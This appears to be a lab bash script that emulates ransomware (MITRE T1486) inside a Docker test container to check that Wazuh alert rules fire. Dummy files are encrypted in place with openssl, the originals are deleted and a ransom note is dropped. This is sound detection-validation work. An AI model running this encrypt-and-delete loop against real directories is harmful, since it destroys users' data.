#!/bin/bash
# ==========================================================================
#  Scenario A - Rancongiciel (MITRE ATT&CK T1486)
#  Reproduit le test Atomic Red Team T1486 ("Data Encrypted for Impact" :
#  chiffrement de fichiers en place par openssl) de facon sure : uniquement
#  dans un dossier de test dedie de SRV-LYON-FS01, sur des fichiers factices.
#  Regles attendues : 100120 (chiffrement de masse), 100121 (extension .encrypted)
# ==========================================================================
set -u
cd "$(dirname "$0")" && . ./lib.sh

TARGET=srv-lyon-fs01
DIR=/srv/partage/_ransomware_test
N=25
banner "Scenario A : Rancongiciel (T1486) sur SRV-LYON-FS01"
SINCE=$(now_utc)

info "Creation de $N fichiers factices dans $DIR (dossier de test dedie)"
docker exec "$TARGET" bash -c "
  rm -rf $DIR && mkdir -p $DIR && cd $DIR
  for i in \$(seq -w 1 $N); do
    echo \"Bordereau de suivi de dechets reglementaires n\$i - donnees factices du lab\" > doc_\$i.txt
  done
"
info "Chiffrement en place facon rancongiciel (openssl AES-256, extension .encrypted)"
docker exec "$TARGET" bash -c "
  cd $DIR
  for f in doc_*.txt; do
    openssl enc -aes-256-cbc -pbkdf2 -pass pass:R4ns0mK3y -in \"\$f\" -out \"\$f.encrypted\" 2>/dev/null
    rm -f \"\$f\"
  done
  echo 'VOS FICHIERS ONT ETE CHIFFRES - ceci est un test de lab' > RANSOM_NOTE.txt
"
info "Fichiers chiffres :"; docker exec "$TARGET" sh -c "ls $DIR | head -5; echo ..."

info "Attente des alertes dans Wazuh"
wait_alert 100121 "$SINCE" 90
wait_alert 100120 "$SINCE" 90
echo; recent_solaris "$SINCE"
echo; info "Nettoyage du dossier de test"; docker exec "$TARGET" rm -rf "$DIR"
